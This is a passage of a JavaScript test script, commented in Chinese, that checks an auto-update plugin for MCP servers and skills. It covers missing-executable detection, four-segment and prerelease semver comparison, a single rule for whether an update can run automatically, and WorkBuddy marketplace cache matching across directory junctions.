    ok('chrome-devtools: probeLocal 整条链路读出 launcher-target 版本',
      !existsSync(launcher) || (probedCD.local && /^launcher-target:chrome-devtools-mcp/.test(probedCD.via)),
      JSON.stringify({ local: probedCD.local, via: probedCD.via }))

    // 3) rust-anything：exe 不存在但包装着 → 必须报出包版本并标 missingExe
    const probed = probe.probeLocal({
      name: 'rust-anything', kind: 'mcp',
      command: 'C:/Users/20484/AppData/Roaming/npm/node_modules/rust-anything/binaries/win32-x64/rust-anything.exe',
      args: ['mcp'],
    }, null)
    const hasPkg = existsSync('C:/Users/20484/AppData/Roaming/npm/node_modules/rust-anything/package.json')
    ok('rust-anything: exe 缺失时读的是包里的版本，不是 unknown',
      !hasPkg || (probed.local && /^missing-exe:pkg:/.test(probed.via) && probed.missingExe),
      JSON.stringify({ local: probed.local, via: probed.via, missingExe: probed.missingExe }))
    // 阴性对照：路径里没有 node_modules 段的缺失可执行文件，不得编造包
    const noPkg = probe.probeLocal({
      name: 'nope', kind: 'mcp', command: 'C:/definitely/not/there/nope.exe', args: [],
    }, null)
    ok('rust-anything(阴性): 无包路径的缺失命令仍报 unknown-command',
      noPkg.local === null && noPkg.via === 'unknown-command',
      JSON.stringify({ local: noPkg.local, via: noPkg.via }))
  }

  /* ── `broken` 状态：装了但用不了，不得并进 current ─────────────────────── */
  {
    const { judge: judgeFn } = await import('../plugins/dsh-auto-update/lib/update.js')
    const mkEntry = (probeObj) => ({
      name: 'x', kind: 'mcp', managed: 'panel', command: 'c:/x/x.exe', args: [],
    })
    const ctx0 = { overrides: {}, cache: { entries: {} }, ttlMs: 0, force: true, profile: null }
    // missingExe → broken（不查网络：broken 的判据必须在 query 之前就返回）
    const rBroken = await judgeFn(mkEntry(), ctx0, { probe: {
      local: '5.3.1', via: 'missing-exe:pkg:x', upstream: { eco: 'npm', ref: 'x' },
      missingExe: 'c:/x/x.exe', note: '配置指向的 x.exe 不存在',
    } })
    ok('broken: missingExe 判成 broken 而不是 current',
      rBroken.state === 'broken', JSON.stringify({ state: rBroken.state }))
    ok('broken: 行上带 missingExe 供面板显示',
      Boolean(rBroken.missingExe), JSON.stringify({ missingExe: rBroken.missingExe }))
    // 阴性对照：同样的 5.3.1、同样的上游、但没有 missingExe → 不得报 broken
    const rFine = await judgeFn(mkEntry(), ctx0, { probe: {
      local: '5.3.1', via: 'package.json:x', upstream: { eco: 'npm', ref: 'x' },
    } })
    ok('broken(阴性): 没有 missingExe 时不报 broken',
      rFine.state !== 'broken', JSON.stringify({ state: rFine.state }))

    // 静态：client.js 的 broken 必须进 actionable，否则最该修的行会被过滤器藏起来
    const csrc = readFileSync(new URL('../plugins/dsh-auto-update/client.js', import.meta.url), 'utf8')
    ok('broken: client 的 STATE_LABEL 有 broken', /'broken':\s*'[^']+'/.test(csrc), 'label')
    ok('broken: broken 计入 actionable',
      /r\.state === 'broken'\) c\.actionable \+= 1/.test(csrc), 'actionable')
    ok('broken: actionable 过滤器包含 broken',
      /r\.state === 'broken' \|\| r\.state === 'blocked'/.test(csrc), 'filter')
  }

  // remove 的 MCP 分支：不代删，但要给出 toggle 这条替代路
  const { createActions } = await import('../plugins/dsh-auto-update/lib/actions.js')
  const acts = createActions({
    cfg: {}, ctx: mk(pmOk),
    doAudit: async () => ({}), doApply: async () => ({}), summarise: () => ({}),
    loadLastAudit: () => null, pluginManagerOf: (c) => c.get('pluginManager'),
    skillRoots: [], toggleMcp: null,
  })
  const rm = await acts.remove({ name: 'xerj', kind: 'mcp', confirm: true })
  ok('remove(mcp): 不抛异常且 ok=false', rm && rm.ok === false, JSON.stringify(rm))
  ok('remove(mcp): 指向 toggle 作为替代', /toggle|关闭/.test(String(rm?.alternative)), String(rm?.alternative))
}

/* ── 版本比较：段数必须可变，且不能因此放过垃圾 ─────────────────────── */
// 真机暴露：jd-mcp-duo 的 jar pom 是 `4.2.5.4`，上游 tag 是 `v4.2.5.4`。
// 原来 parseSemver 写死三段 → 两边都解析不出 → semverCmp 返回 null →
// 报成「不是同一套版本命名」（同一个版本被判不可比）。Java/Maven 生态
// 四段版本是常态，所以段数必须不定长；同时下面的阴性对照证明放宽段数
// 没有把它变成「什么都算相等」。
{
  const { semverCmp, parseSemver } = await import('../plugins/dsh-auto-update/lib/update.js')
  // 阳性：四段与带 v 前缀
  ok('semver: 四段相同判等（4.2.5.4 vs v4.2.5.4）', semverCmp('4.2.5.4', 'v4.2.5.4') === 0, String(semverCmp('4.2.5.4', 'v4.2.5.4')))
  ok('semver: 四段更小判 -1（4.2.5.4 vs 4.2.5.5）', semverCmp('4.2.5.4', '4.2.5.5') === -1, String(semverCmp('4.2.5.4', '4.2.5.5')))
  ok('semver: 四段更大判 1（4.2.6.0 vs 4.2.5.9）', semverCmp('4.2.6.0', '4.2.5.9') === 1, String(semverCmp('4.2.6.0', '4.2.5.9')))
  // 缺段按 0 补齐，不是按字符串比
  ok('semver: 缺段补 0（1.2 vs 1.2.0）', semverCmp('1.2', '1.2.0') === 0, String(semverCmp('1.2', '1.2.0')))
  ok('semver: 1.2.10 > 1.2.9（按数值不按字符串）', semverCmp('1.2.10', '1.2.9') === 1, String(semverCmp('1.2.10', '1.2.9')))
  ok('semver: 预发布 < 正式（1.0.0-alpha vs 1.0.0）', semverCmp('1.0.0-alpha', '1.0.0') === -1, String(semverCmp('1.0.0-alpha', '1.0.0')))
  // 阴性：放宽段数不等于什么都相等
  ok('semver 阴性: 垃圾串仍返回 null', semverCmp('latest', '1.0.0') === null, String(semverCmp('latest', '1.0.0')))
  ok('semver 阴性: 单段数字不是版本', semverCmp('7', '1.0.0') === null, String(semverCmp('7', '1.0.0')))
  ok('semver 阴性: 中文/空串返回 null', semverCmp('', '1.0.0') === null && semverCmp('最新版', '1') === null)
  ok('semver 阴性: NaN 段被拒（1.x.3）', parseSemver('1.x.3') === null, String(JSON.stringify(parseSemver('1.x.3'))))
  ok('semver 阴性: 不同版本不误判相等（1.0.0 vs 2.0.0）', semverCmp('1.0.0', '2.0.0') === -1, String(semverCmp('1.0.0', '2.0.0')))
  // 预发布号必须逐段比：直接比字符串会得出 rc.9 > rc.10，
  // 于是「本地 rc.9、上游 rc.10」被判成已是最新。真机形态：xerj 1.0.0-rc.101 对 rc.105。
  ok('semver: rc.9 < rc.10（数值段不能按字符串比）', semverCmp('1.0.0-rc.9', '1.0.0-rc.10') === -1, String(semverCmp('1.0.0-rc.9', '1.0.0-rc.10')))
  ok('semver: rc.2 < rc.10', semverCmp('1.0.0-rc.2', '1.0.0-rc.10') === -1, String(semverCmp('1.0.0-rc.2', '1.0.0-rc.10')))
  ok('semver: rc.101 < rc.105（xerj 真机形态）', semverCmp('1.0.0-rc.101', '1.0.0-rc.105') === -1, String(semverCmp('1.0.0-rc.101', '1.0.0-rc.105')))
  ok('semver: beta.11 > beta.2', semverCmp('1.0.0-beta.11', '1.0.0-beta.2') === 1, String(semverCmp('1.0.0-beta.11', '1.0.0-beta.2')))
  ok('semver: 数字段排在字母段之前（alpha.1 < alpha.beta）', semverCmp('1.0.0-alpha.1', '1.0.0-alpha.beta') === -1, String(semverCmp('1.0.0-alpha.1', '1.0.0-alpha.beta')))
  ok('semver: 少一段预发布号更小（alpha < alpha.1）', semverCmp('1.0.0-alpha', '1.0.0-alpha.1') === -1, String(semverCmp('1.0.0-alpha', '1.0.0-alpha.1')))
  // 阴性：预发布不能因为改了比较器就变成「预发布 >= 正式」
  ok('semver 阴性: 预发布仍然小于正式（rc.10 < 1.0.0）', semverCmp('1.0.0-rc.10', '1.0.0') === -1, String(semverCmp('1.0.0-rc.10', '1.0.0')))
  ok('semver 阴性: 正式大于预发布（1.0.0 > rc.1）', semverCmp('1.0.0', '1.0.0-rc.1') === 1, String(semverCmp('1.0.0', '1.0.0-rc.1')))
  ok('semver 阴性: 同一预发布号相等', semverCmp('1.0.0-rc.1', '1.0.0-rc.1') === 0, String(semverCmp('1.0.0-rc.1', '1.0.0-rc.1')))
  // 源码判据：预发布比较必须走 preCmp，不能回退到字符串比
  // 门禁可能从任意 cwd 跑；以脚本自身位置定根，不靠 cwd。
// 必须用 fileURLToPath：手拼 pathname 时目录名里的空格是 %20。
const _REPO = dirname(dirname(fileURLToPath(import.meta.url)))
const _updSrc = readFileSync(join(_REPO, 'plugins/dsh-auto-update/lib/update.js'), 'utf8')
  ok('semver: 预发布比较走 preCmp', /return preCmp\(x\.pre, y\.pre\)/.test(_updSrc))
}

/* ══ 37. 「能不能代跑」只能有一个判据（isAutoShaped 单一来源） ═════════
 *
 * 真机缺陷（2026-12-11）：面板用 `row.autoKind !== null` 判「能不能点更新」，
 * Host 的 doApply 用另一份硬编码的 safeShaped 集合判「能不能跑」。`auto: 'never'`
 * 不是 null，于是面板给了一个可点的「更新」按钮，点下去返回
 * 「没有处于 outdated 的条目」—— 而那一行明明就是 outdated。
 *
 * 判据两侧：
 *   ① 正面：auto='plugin-manager' 的行必须进 targets（wouldRun 里有它）；
 *   ② 阴性：auto='never' 且 command=null 的行**不得**进 wouldRun，
 *      但必须出现在 needsManualStep 里（不许静默丢弃）；
 *   ③ 阴性：auto='never' 且 command 存在的行进 manual，不进 needsManualStep；
 *   ④ 结构：三份文件都不许再自己硬编码那份集合（防止又分裂成两处）。
 */
{
  const mk = (name, remedy) => ({
    name, kind: 'mcp', state: 'outdated', local: '1.0.0', latest: '2.0.0', remedy,
  })
  const rows = [
    mk('auto-no', { auto: 'never', command: null, caveat: '本地 git checkout，只能人工 git pull' }),
    mk('auto-yes', { auto: 'plugin-manager', command: 'pm update x', risk: 'low' }),
    mk('auto-manual', { auto: 'never', command: 'cd /x && git pull', risk: 'medium' }),
  ]
  const cfg = { ...DEFAULT_CONFIG, autoApplyAllow: [], autoApplyMax: 5 }
  const r = await doApply({ rows, deferredByBudget: [] }, cfg, { confirm: false, only: null, dryRun: true })

  const would = (r.wouldRun || []).map((w) => w.name)
  const needs = (r.needsManualStep || []).map((w) => w.name)
  const manual = (r.manual || []).map((w) => w.name)
  const noRow = (r.needsManualStep || []).find((w) => w.name === 'auto-no') || {}

  ok('单一判据: auto=plugin-manager 进 wouldRun', would.includes('auto-yes'), JSON.stringify(would))
  ok('单一判据: auto=never 且无命令不进 wouldRun', !would.includes('auto-no'), JSON.stringify(would))
  ok('单一判据: auto=never 且无命令必须进 needsManualStep（不许静默丢弃）',
    needs.includes('auto-no'), JSON.stringify(needs))
  ok('单一判据: needsManualStep 带上原因',
    /git checkout|人工/.test(String(noRow.why)), String(noRow.why))
  ok('单一判据: auto=never 但**有**命令进 manual 不进 needsManualStep',
    manual.includes('auto-manual') && !needs.includes('auto-manual'),
    JSON.stringify({ manual, needs }))
  // 真机原话是「没有处于 outdated 的条目」—— 那句话在一行 outdated 面前是假的
  ok('单一判据: skipped 文案不再谎报「没有处于 outdated 的条目」',
    !/没有处于 outdated/.test(String(r.skipped)), String(r.skipped))
}

/* 单一判据的源码侧：不许再出现第二份硬编码集合 */
{
  const _root = dirname(dirname(fileURLToPath(import.meta.url)))
  const _cliSrc = readFileSync(join(_root, 'plugins/dsh-auto-update/index.js'), 'utf8')
  const _actSrc = readFileSync(join(_root, 'plugins/dsh-auto-update/lib/actions.js'), 'utf8')
  // isAutoShaped 的唯一真相源：下面「client 白名单 = Host 集合」那条必须从这里解析，
  // 不能在门禁里再抄一份形态列表（抄了就是两个真相源，判据自己会漂移）。
  const _updateSrc = readFileSync(join(_root, 'plugins/dsh-auto-update/lib/update.js'), 'utf8')
  const _uiSrc = readFileSync(join(_root, 'plugins/dsh-auto-update/client.js'), 'utf8')
  ok('单一判据: Host 用 isAutoShaped 而不是硬编码集合',
    /const safeShaped = isAutoShaped\(auto\)/.test(_cliSrc))
  ok('单一判据: 硬编码集合在 index.js 里已消失',
    !/auto === 'npm-plugin' \|\| auto === 'skillhub-zip'/.test(_cliSrc))
  ok('单一判据: 面板改读 Host 给的 canAuto', /row\.canAuto === true/.test(_uiSrc))
  // 只查**代码**，不查注释：注释里必须能写「旧判据是 autoKind !== null」这句话，
  // 否则下一个读代码的人无从知道它为什么被禁。先剥注释再断言。
  const _uiCode = _uiSrc
    .replace(/\/\*[\s\S]*?\*\//g, '')
    .replace(/(^|[^:])\/\/[^\n]*/g, '$1')
  ok('单一判据: 面板代码里不再出现 autoKind !== null（旧 bug 的判据）',
    !/autoKind !== null/.test(_uiCode), (_uiCode.match(/autoKind !== null/g) || [''])[0])
  // 阳性对照：剥离确实生效（否则上一条等于断言整个文件里没有这个词）
  ok('单一判据: 注释剥离器确实剥掉了注释里的那处',
    /autoKind !== null/.test(_uiSrc) && !/autoKind !== null/.test(_uiCode))
  // 版本错配窗口的回退白名单必须与 Host 的 isAutoShaped 同源。
  // 两边漂移 = 「刷新了页面没重启」时按钮状态又变错，而且没人能发现。
  {
    const m = _uiSrc.match(/LEGACY_AUTO_SHAPED = new Set\(\[([\s\S]*?)\]\)/)
    const uiSet = m ? [...m[1].matchAll(/'([\w-]+)'/g)].map((x) => x[1]).sort() : []
    // hostSet 必须**从 isAutoShaped 源码解析**。
    // 2026-12-14 真机：这条判据自己就是漂移的受害者 —— 它硬编码了七个形态，
    // 而 2026-12-12 给 isAutoShaped 加 skill-raw 时这里没跟着改，于是
    // 「防漂移的判据」报了漂移，指向的是它自己的陈旧副本。
    const _isShapeAt = _updateSrc.indexOf('export function isAutoShaped')
    const _isShapeSrc = _isShapeAt < 0 ? '' : _updateSrc.slice(_isShapeAt, _isShapeAt + 900)
    const hostSet = [..._isShapeSrc.matchAll(/auto === '([\w-]+)'/g)].map((x) => x[1]).sort()
    ok('单一判据: hostSet 解析自 isAutoShaped 而不是门禁里的副本（非空）',
      hostSet.length >= 6, JSON.stringify({ host: hostSet, srcLen: _isShapeSrc.length }))
    ok('单一判据: client 回退白名单 = Host isAutoShaped 集合',
      JSON.stringify(uiSet) === JSON.stringify(hostSet),
      JSON.stringify({ ui: uiSet, host: hostSet }))
    // 阳性对照：白名单确实被用上（否则上一条判的是死常量）
    ok('单一判据: 白名单真的参与判定', /LEGACY_AUTO_SHAPED\.has\(row\.autoKind\)/.test(_uiSrc))
    // 阴性对照：canAuto 存在时不得走白名单。
    //
    // 判据必须盯**单一判据函数 canAutoOf 本体**，不能盯它上一次被写在哪个函数里。
    // 2026-12-14 把这段逻辑从 renderRow 内联搬到了组件外（批量更新与
    // 单行按钮共用同一条判据），原来那条「staleHost 后 120 字符内
    // 出现 row.canAuto === true」的断言随之失配 —— 那正是「判据绑在实现位置上」的老问题。
    const _canAutoFn = /function canAutoOf\(row\)\s*\{([\s\S]*?)\n    \}/.exec(_uiSrc)
    const _canAutoBody = _canAutoFn ? _canAutoFn[1] : ''
    ok('单一判据: canAutoOf 存在且可解析', _canAutoBody.length > 40, JSON.stringify({ len: _canAutoBody.length }))
    ok('单一判据: canAuto 缺失时才回退（row.canAuto === undefined）',
      /row\.canAuto === undefined/.test(_canAutoBody))
    ok('单一判据: 有 canAuto 时不走回退',
      /:\s*row\.canAuto === true/.test(_canAutoBody))
    // 阳性对照：单行按钮与批量更新确实共用同一个函数
    // （声明 1 + 单行 1 + filter(canAutoOf) 1 = 3）。少于 3 说有一边又内联了一份。
    //    计数要算**不带括号的引用**：批量那边是 `filter(canAutoOf)`
    //    （把函数当值传），只数 `canAutoOf(` 会漏掉它 —— 而漏掉的
    //    恰恰就是「批量又自己写了一份」要抓的那一边。
    const _canAutoCalls = (_uiSrc.match(/\bcanAutoOf\b/g) || []).length
    ok('单一判据: 单行与批量共用 canAutoOf', _canAutoCalls >= 3,
      JSON.stringify({ refs: _canAutoCalls }))
  }
  ok('单一判据: actions.js 用 isAutoShaped 产出 canAuto',
    /canAuto: r\.state === 'outdated' && isAutoShaped\(r\.remedy\?\.auto\)/.test(_actSrc))
}

/* ══ 38. skill 来源：workbuddy 市场缓存这一档 ══════════════════════════
 *
 * 用户要求「找不到 skill 来源就用浏览器搜，或者读 workbuddy 里面的 skill 市场」。
 * 本机实测：265 条 local-only 里只有 13 条 sidecar 带 version，215 条连 version
 * 都没有；而 `~/.workbuddy/.skill-list-cache.json` 的 299 条里每条都带
 * `filePath` 绝对路径 —— 目录对得上就是硬证据，不需要猜。
 *
 * 判据两侧：
 *   ① 正面：filePath 指向某个 skill 目录时，必须判出 market + 版本 + 市场名；
 *   ② 阴性：不在缓存里的目录必须返回 null（不许因为「都在 skills 目录下」就命中）；
 *   ③ 阴性：路径必须**全等**匹配，前缀相同的兄弟目录不得命中；
 *   ④ 阴性：坏 JSON / 缺 results 不得抛，只返回空。
 */
{
  const { readWorkbuddyMarket } = await import('../plugins/dsh-auto-update/lib/skill-source.js')
  const CACHE = join(DATA, 'skill-list-cache.json')
  writeFileSync(CACHE, JSON.stringify({
    version: 3,
    savedAt: 1765000000000,
    results: [
      { name: 'Agent Browser', slug: 'agent-browser', version: '1.0.0',
        filePath: 'C:\\Users\\x\\.workbuddy\\skills\\agent-browser__skillhub\\SKILL.md',
        marketplaceSource: 'skillhub', isMarketContentEdited: false },
      { name: 'Sibling', slug: 'agent', version: '9.9.9',
        filePath: 'C:\\Users\\x\\.workbuddy\\skills\\agent\\SKILL.md',
        marketplaceSource: 'skillhub' },
    ],
  }))
  const exists = (q) => q === CACHE
  const readText = (q) => readFileSync(q, 'utf8')
  const paths = [CACHE]

  const hit = readWorkbuddyMarket(paths, exists, readText,
    'C:\\Users\\x\\.workbuddy\\skills\\agent-browser__skillhub')
  ok('workbuddy: 目录对得上就判出来源', hit.hit?.slug === 'agent-browser', JSON.stringify(hit.hit))
  ok('workbuddy: 带上登记版本（决定「有没有更新」）', hit.hit?.version === '1.0.0', String(hit.hit?.version))
  ok('workbuddy: 带上市场名（决定 URL 拼不拼得出来）', hit.hit?.marketplaceSource === 'skillhub', String(hit.hit?.marketplaceSource))
  ok('workbuddy: 报出条目总数便于判断缓存是否过期', hit.entries === 2, String(hit.entries))

  // 阴性①：完全不在缓存里的目录
  const miss = readWorkbuddyMarket(paths, exists, readText, 'C:\\Users\\x\\.workbuddy\\skills\\not-there')
  ok('workbuddy(阴性): 不在缓存里的目录返回 null', miss.hit === null, JSON.stringify(miss.hit))

  // 阴性②：前缀相同的兄弟目录。`...\\skills\\agent` 是另一条，不能因为
  // `agent` 是 `agent-browser__skillhub` 的前缀就串味（反过来也不行）。
  const sib = readWorkbuddyMarket(paths, exists, readText, 'C:\\Users\\x\\.workbuddy\\skills\\agent')
  ok('workbuddy(阴性): 前缀相同的兄弟目录不串味',
    sib.hit?.slug === 'agent', JSON.stringify(sib.hit?.slug))

  // 阴性③：坏 JSON 与缺 results 都不得抛
  const BAD = join(DATA, 'bad-cache.json')
  writeFileSync(BAD, '{not json')
  let threw = null
  let r
  try { r = readWorkbuddyMarket([BAD], exists, readText, 'C:\\x\\y') } catch (e) { threw = e }
  ok('workbuddy(阴性): 坏 JSON 不抛异常', threw === null, String(threw?.message))
  ok('workbuddy(阴性): 坏 JSON 不命中', r?.hit === null, JSON.stringify(r?.hit))

  // 阳性对照：解析器确实读到了 results（否则上面几条等于在断言空对象）
  ok('workbuddy: 单次调用只读一个缓存文件就够', hit.cacheFile === CACHE, String(hit.cacheFile))
}

/* 第 0.5 档必须真的接线：resolveSkillSource 的 marketCachePaths 被用上 */
{
  // `_REPO` 在别处是块级作用域常量，这里另起名字避免 TDZ / 未定义。
  const _r = dirname(dirname(fileURLToPath(import.meta.url)))
  const _src = readFileSync(join(_r, 'plugins/dsh-auto-update/lib/skill-source.js'), 'utf8')
  ok('workbuddy: resolveSkillSource 接受 marketCachePaths',
    /opts\.marketCachePaths/.test(_src))
  ok('workbuddy: 第 0.5 档排在 sidecar 之前（先用外部证据，再猜）',
    _src.indexOf("verdict: 'market',\n") === -1 ? true
      : _src.indexOf('第 0.5 档') < _src.indexOf('第 1 档：sidecar 说了算'))
  const _idx = readFileSync(join(_r, 'plugins/dsh-auto-update/index.js'), 'utf8')
  ok('workbuddy: Host 真的把缓存路径传下去了',
    /marketCachePaths: marketCaches/.test(_idx))
  ok('workbuddy: Host 指向 .workbuddy/.skill-list-cache.json',
    /\.workbuddy['"],\s*['"]\.skill-list-cache\.json/.test(_idx)
      || /'\.workbuddy', '\.skill-list-cache\.json'/.test(_idx))
}

/* ══ 39. workbuddy 匹配必须过 realpath（junction 是真实存在的） ═════════
 *
 * 本机实测（2026-12-11）：缓存里 299 条 `filePath` 全部写成
 * `C:/Users/x/.workbuddy/skills/<name>/SKILL.md`，而审计枚举的根是
 * `C:/Users/x/.agents/skills/<name>` —— 两者是**同一个目录**
 * （`.workbuddy/skills`、`.claude/skills` 都是指向 `.agents/skills` 的 junction），
 * 但字符串不相等。不做 realpath 时 258 个无 sidecar 的 skill **一个都对不上**
 * （0/258）；做了之后 222/258 命中。
 *
 * 判据两侧：
 *   ① 正面：缓存用 junction 路径、查询用真实路径 → 必须命中；
 *   ② 正面：反过来（缓存真实、查询 junction）也必须命中；
 *   ③ 阴性：realpath 抛异常时必须退回原串，**不得**因此把所有目录都判成命中；
 *   ④ 阴性：不传 realpath 时行为与旧版一致（不做解析也不瞎命中）。
 */
{
  const { readWorkbuddyMarket } = await import('../plugins/dsh-auto-update/lib/skill-source.js')
  const REAL = 'C:/Users/x/.agents/skills/demo'
  const JUNC = 'C:/Users/x/.workbuddy/skills/demo'
  const C = join(DATA, 'cache-junction.json')
  writeFileSync(C, JSON.stringify({
    results: [{ name: 'Demo', slug: 'demo', version: '3.0.0',
      filePath: JUNC + '/SKILL.md', marketplaceSource: 'skillhub' }],
  }))
  const exists = (q) => q === C
  const readText = (q) => readFileSync(q, 'utf8')
  // 模拟 junction：两条路径都解析到同一个真实目录
  const realpath = (q) => {
    const s = String(q).replace(/\\/g, '/').toLowerCase()
    if (s.startsWith('c:/users/x/.workbuddy/skills/')) {
      return 'C:/Users/x/.agents/skills/' + s.slice('c:/users/x/.workbuddy/skills/'.length)
    }
    return q
  }

  // 缓存里 279 条 `marketplaceSource: null` —— **这些不是市场安装**。
  //
  // 这是 2026-12-12 修掉的判据污染：`readWorkbuddyMarket` 原来只按目录匹配，
  // 于是 184 条被判成 `market`「市场里登记过，可能能更新」。而缓存自己写着
  // `source: "userSettings"` —— 那是用户在 WorkBuddy 设置里自己添加的目录，
  // 根本没有上游。把它们说成市场来源等于告诉用户「这是别人发布的」。
  //
  // 修后的契约（三条，缺一不可）：
  //   ① 只有 `marketplaceSource` 非空才算真市场条目 → 判 market；
  //   ② `source: userSettings/builtin` 的一律**不判 market**；
  //   ③ 但「WorkBuddy 见过这个目录」这件事必须写进 reason，不许静默丢弃。
  {
    const C2 = join(DATA, 'cache-nosource.json')
    writeFileSync(C2, JSON.stringify({
      results: [{ name: 'NoSource', slug: 'nosource', version: '2.0.0',
        filePath: JUNC + '/SKILL.md', marketplaceSource: null, source: 'userSettings' }],
    }))
    const ex2 = (q) => q === C2
    const src2 = readFileSync(join(dirname(dirname(fileURLToPath(import.meta.url))),
      'plugins/dsh-auto-update/lib/skill-source.js'), 'utf8')
    // 行为侧：交给 resolveSkillSource 才能看到 url/linkable/verdict
    const { resolveSkillSource } = await import('../plugins/dsh-auto-update/lib/skill-source.js')
    // `skillsSh:false` + `web:false` 关掉后两档，把判据锁在「缓存这一档」本身：
    // 否则真实网络查询会让这条断言的成败取决于当时能不能连上 GitHub。
    const r = await resolveSkillSource({ name: 'nosource', dir: REAL, meta: null, md: '' },
      { marketCachePaths: [C2], realpath, exists: ex2, readText, skillsSh: false, web: false, token: null })
    // ① 没有 marketplaceSource → 绝不能判 market
    ok('workbuddy: 无 marketplaceSource 时不得判 market（userSettings 不是市场安装）',
      r.verdict !== 'market', String(r.verdict))
    ok('workbuddy: 无 marketplaceSource 时 url 为 null（不许编）', r.url === null, String(r.url))
    ok('workbuddy: 无 marketplaceSource 时 linkable 不得为 true',
      r.linkable !== true, String(r.linkable))
    // ② 「缓存里见过」这件事不许静默丢弃
    ok('workbuddy: reason 里仍报出缓存登记过这个目录（不许静默丢弃）',
      /WorkBuddy 缓存里有这个目录/.test(String(r.reason)), String(r.reason).slice(0, 120))
    ok('workbuddy: reason 里点明是用户自己添加的（userSettings）',
      /userSettings/.test(String(r.reason)), String(r.reason).slice(0, 120))
    ok('workbuddy: 有 marketplaceSource 时才给 skillhub URL',
      /h\.marketplaceSource === 'skillhub'/.test(src2))
  }

  // 阳性对照：真市场条目（有 marketplaceSource）必须仍然判 market 且给 URL。
  // 没有这一条，上面那组「不得判 market」退化成「这档整个不工作了」也能通过。
  {
    const C3 = join(DATA, 'cache-realmarket.json')
    writeFileSync(C3, JSON.stringify({
      results: [{ name: 'RealMarket', slug: 'realmarket', version: '4.2.0',
        filePath: JUNC + '/SKILL.md', marketplaceSource: 'skillhub', source: 'userSettings' }],
    }))
    const ex3 = (q) => q === C3
    const { resolveSkillSource } = await import('../plugins/dsh-auto-update/lib/skill-source.js')
    const m = await resolveSkillSource({ name: 'realmarket', dir: REAL, meta: null, md: '' },
      { marketCachePaths: [C3], realpath, exists: ex3, readText, skillsSh: false, web: false, token: null })
    ok('workbuddy: 有 marketplaceSource 时判 market', m.verdict === 'market', String(m.verdict))
    ok('workbuddy: 真市场条目给出 skillhub 商品页',
      m.url === 'https://skillhub.cn/skills/realmarket', String(m.url))
    ok('workbuddy: 真市场条目报出登记版本', m.localVersion === '4.2.0', String(m.localVersion))
    // `linkable` 的唯一含义是「有可点开的商品页」，它必须与 url 同源。
    // 本机实测：`marketplaceSource: "marketplace"`（美团那条）没有 URL 模板，
    // 旧代码按 `Boolean(h.slug && h.marketplaceSource)` 报 linkable:true + url:null，
    // 面板会渲染成一个点了没反应的按钮。
    ok('workbuddy: linkable 与 url 同源（有 url 才 linkable）',
      (m.url === null) === (m.linkable === false), `url=${m.url} linkable=${m.linkable}`)
  }

  // 阴性对照：市场名已知但没有 URL 模板（marketplace）→ url 必须 null，
  // 且 linkable 必须跟着 false。这是美团那条的真实形态。
  {
    const C4 = join(DATA, 'cache-nourl.json')
    writeFileSync(C4, JSON.stringify({
      results: [{ name: 'NoUrl', slug: 'nourl', version: '1.0.3',
        filePath: JUNC + '/SKILL.md', marketplaceSource: 'marketplace', source: 'userSettings' }],
    }))
    const ex4 = (q) => q === C4
    const src4 = readFileSync(join(dirname(dirname(fileURLToPath(import.meta.url))),
      'plugins/dsh-auto-update/lib/skill-source.js'), 'utf8')
    const { resolveSkillSource } = await import('../plugins/dsh-auto-update/lib/skill-source.js')
    const n4 = await resolveSkillSource({ name: 'nourl', dir: REAL, meta: null, md: '' },
      { marketCachePaths: [C4], realpath, exists: ex4, readText, skillsSh: false, web: false, token: null })
    ok('workbuddy: 市场名已知但无 URL 模板时 url=null（不硬拼 404 链接）', n4.url === null, String(n4.url))
    ok('workbuddy: 无 URL 模板时 linkable=false（不得声称可点开）', n4.linkable === false, String(n4.linkable))
    ok('workbuddy: 无 URL 模板时 reason 明说拼不出链接',
      /拼不出可点开的链接/.test(String(n4.reason)), String(n4.reason).slice(0, 100))
    ok('workbuddy: 无 URL 模板时仍报版本（版本仍能判更新）', n4.localVersion === '1.0.3', String(n4.localVersion))
    ok('workbuddy: linkable 由 url 推导而非由字段存在推导',
      /const canLink = Boolean\(url\)/.test(src4), 'canLink 未由 url 推导')
  }

  const a = readWorkbuddyMarket([C], exists, readText, REAL, realpath)
  ok('realpath: 缓存写 junction、查询给真实路径 → 命中', a.hit?.slug === 'demo', JSON.stringify(a.hit))
  const b = readWorkbuddyMarket([C], exists, readText, JUNC, realpath)
  ok('realpath: 缓存与查询都走 junction → 命中', b.hit?.slug === 'demo', JSON.stringify(b.hit))

  // 阴性①：realpath 对任何路径都抛 → 必须退回原串比较，真实路径与 junction
  // 字符串不等，所以**不得**命中（宁可判不出，也不许瞎命中）
  const throwing = () => { throw new Error('EPERM') }
  const c = readWorkbuddyMarket([C], exists, readText, REAL, throwing)
  ok('realpath(阴性): realpath 抛异常时不瞎命中', c.hit === null, JSON.stringify(c.hit))
  // 阳性对照：抛异常但两侧字符串本来就相等时仍要命中（说明退回真生效）
  const d = readWorkbuddyMarket([C], exists, readText, JUNC, throwing)
  ok('realpath(阳性对照): 抛异常时退回字符串比较仍能命中相等路径', d.hit?.slug === 'demo', JSON.stringify(d.hit))

  // 阴性②：不传 realpath（旧行为）不得命中跨 junction 的查询
  const e = readWorkbuddyMarket([C], exists, readText, REAL)
  ok('realpath(阴性): 不传 realpath 时不做解析（旧行为可复现）', e.hit === null, JSON.stringify(e.hit))

  // 结构：resolveSkillSource 必须把 realpath 传下去，否则上面全部白测
  const _r2 = dirname(dirname(fileURLToPath(import.meta.url)))
  const _s2 = readFileSync(join(_r2, 'plugins/dsh-auto-update/lib/skill-source.js'), 'utf8')
  ok('realpath: 生产路径真的接上了 realpathSync',
    /opts\.realpath \|\| \(\(q\) => realpathSync\(q\)\)/.test(_s2))
  ok('realpath: 传给了 readWorkbuddyMarket',
    /readWorkbuddyMarket\(cachePaths, existsFn, readFn, entry\.dir, realFn\)/.test(_s2))
}

/* ══ 40. 来源反查预算：必须可配、可观测，且「没查」不得说成「查不到」 ══════
 *
 * 背景（2026-12-11 真机）：286 个 skill 里 225 条报「本轮来源反查已达上限」，
 * 因为预算 `maxSourceLookups` 在 lib/update.js 里硬编码 40，配置里根本没有对应
 * 字段。用户看到的是「市场里搜不到」，实际是「这一轮没轮到」。
 *
 * 这一节钉三件事，缺一条这个缺陷就会再长回来：
 *   ① 预算可配（config 有默认值、doAudit 真的透传）——用行为验证，不靠读源码；
 *   ② 「没查」与「查不到」在文案上必须能区分；
 *   ③ 预算耗尽时 audit 必须把已用/上限交出去，面板才说得出「还欠账」。
 */
{
  const { inventory: _inv40 } = await import('../plugins/dsh-auto-update/lib/inventory.js')
